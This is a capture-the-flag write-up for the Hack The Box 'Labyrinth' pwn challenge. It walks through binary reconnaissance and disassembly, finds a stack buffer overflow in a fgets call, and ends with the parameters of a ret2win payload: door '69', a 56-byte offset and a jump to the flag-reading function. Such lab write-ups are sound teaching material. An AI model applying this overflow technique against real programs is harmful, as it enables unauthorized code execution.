Title: "Labyrinth - Pwn"  
platform: "Hack The Box"  
category: "Pwn"  
difficulty: "Easy"  
points: 975  
status: "Completed"  
tags:

- HTB
    
- Pwn
    
- Binary-Exploitation
    
- Buffer-Overflow
    
- Ret2Win
    
- Linux
    

---



# Labyrinth

> [!info] Challenge Information
> 
> - **Platform:** Hack The Box
>     
> - **Category:** Pwn
>     
> - **Difficulty:** Easy
>     
> - **Points:** 975
>     
> - **Technique:** Stack Buffer Overflow / Ret2Win
>     
> - **Architecture:** AMD64
>     
> - **Status:** Completed
>     

## 1. Challenge Description

You find yourself trapped in a mysterious labyrinth, with only one chance to escape. Choose the correct door wisely, for the wrong choice could have deadly consequences.

## 2. Initial Reconnaissance

First, inspect the provided scenario files.

```
cd /home/kali/Desktop/CTF/Tryout

ls
file pwn_labyrinth.zip
unzip -l pwn_labyrinth.zip
```

The ZIP archive contains:

```
challenge/
├── glibc/
│   ├── ld-linux-x86-64.so.2
│   └── libc.so.6
├── labyrinth
└── flag.txt
```

Extract the challenge files:

```
unzip -o pwn_labyrinth.zip -d labyrinth_files

cd labyrinth_files/challenge
```

## 3. Binary Identification

Identify the executable:

```
file labyrinth
```

**Result:**

```
ELF 64-bit LSB executable
x86-64
Dynamically linked
Not stripped
```

Check binary protections:

```
checksec --file=labyrinth
```

**Protection Results:**




|Protection|Status|
|---|---|
|RELRO|Full RELRO|
|Stack Canary|Disabled|
|NX|Enabled|
|PIE|Disabled|

> [!important] Security Observations
> 
> - No Stack Canary: Stack corruption is not detected by a canary.
>     
> - NX Enabled: Stack execution is prevented.
>     
> - No PIE: Binary function addresses remain fixed.
>     
> - Full RELRO: GOT overwrite is not a suitable approach here.
>     

## 4. Binary Reconnaissance

Inspect available symbols:

```
nm -n labyrinth
```

Important functions:

```
0000000000401255 T escape_plan
0000000000401325 T read_num
000000000040137b T banner
00000000004013ae T setup
0000000000401405 T main
```

The most interesting function is:

```
escape_plan = 0x401255
```

Inspect available strings:

```
strings -n 4 labyrinth
```

Interesting strings:

```
Congratulations on escaping!
Here is a sacred spell to help you continue your journey:

./flag.txt

Select door:

Would you like to change the door you chose?

Fly like a bird and be free!
```

The binary contains a function that reads `flag.txt`. This suggests a possible Ret2Win attack.




## 5. Main Function Analysis

Disassemble the main function:

```
objdump -d -M intel --disassemble=main labyrinth
```

Important instructions:

```
0000000000401405 <main>:

401405: push rbp
401406: mov rbp,rsp
401409: sub rsp,0x30
```

The function reserves `0x30` bytes (48 bytes) for local stack storage.

### 5.1 Door Selection

The program allocates memory and reads the first input:

```
401544: mov edi,0x10
401549: call malloc@plt

401565: call fgets@plt
```

The first input is checked using `strncmp()`.

```
40157d: call strncmp@plt
...
401599: call strncmp@plt
```

From the `.rodata` section, the accepted values are:

```
69
069
```

Inspect the relevant strings:

```
objdump -s -j .rodata labyrinth
```

The correct door selection is:

```
69
```

### 5.2 Identifying the Buffer Overflow

The important instructions:

```
4015c2: mov rdx,QWORD PTR [stdin]
4015c9: lea rax,[rbp-0x30]
4015cd: mov esi,0x44
4015d5: call fgets@plt
```

Analysis:

- Buffer location: `[rbp-0x30]`
    
- Buffer allocation: 48 bytes
    
- `fgets()` size argument: `0x44` (68 bytes)
    
- Maximum input characters: 67 bytes, plus the terminating null byte.
    

The input can therefore overflow the 48-byte buffer.

### 5.3 Calculating the Return Address Offset

Stack layout:

```
+---------------------------+
|       Return Address      |  8 bytes
+---------------------------+
|         Saved RBP         |  8 bytes
+---------------------------+
|                           |
|       Local Buffer        | 48 bytes
|                           |
+---------------------------+
```

Calculation:

```
Buffer Size = 48 bytes
Saved RBP   =  8 bytes
-----------------------
RIP Offset  = 56 bytes
```

Therefore:

```
Offset = 56
```

## 6. Identifying the Win Function

Disassemble `escape_plan()`:

```
objdump -d -M intel --disassemble=escape_plan labyrinth
```

Function address:

```
0x401255
```

Important assembly:

```
401255: push rbp
401256: mov rbp,rsp
401259: sub rsp,0x10
```

The function opens the flag file:




```
4012b0: mov esi,0x0
4012b5: lea rdi,[rip+0xfba]
4012c1: call open@plt
```

The filename is:

```
./flag.txt
```

It then reads the contents and prints them.

This function provides the intended Ret2Win target.

## 7. Finding RET Gadgets

Inspect the available RET instructions:

```
objdump -d -M intel labyrinth | grep -B 2 -A 1 -E '\bret\b'
```

Several RET instructions are available.

For this exploit, the function entry at:

```
0x401256
```

was selected.

This skips the initial `push rbp` instruction and provides the required stack alignment for the tested exploit.

## 8. Local Exploitation

First, run the binary:

```
./labyrinth
```

Select the correct door:

```
>> 69
```

The program displays:

```
You are heading to open the door but you suddenly see something on the wall:

"Fly like a bird and be free!"

Would you like to change the door you chose?

>>
```

This is the vulnerable input prompt.

### 8.1 Constructing the Payload

Payload structure:

```
A × 56 + escape_plan address
```

Parameters:

|Parameter|Value|
|---|---|
|Door|`69`|
|Offset|`56`|
|Target|`0x401256`|
|Architecture|AMD64|
|Technique|Ret2Win|







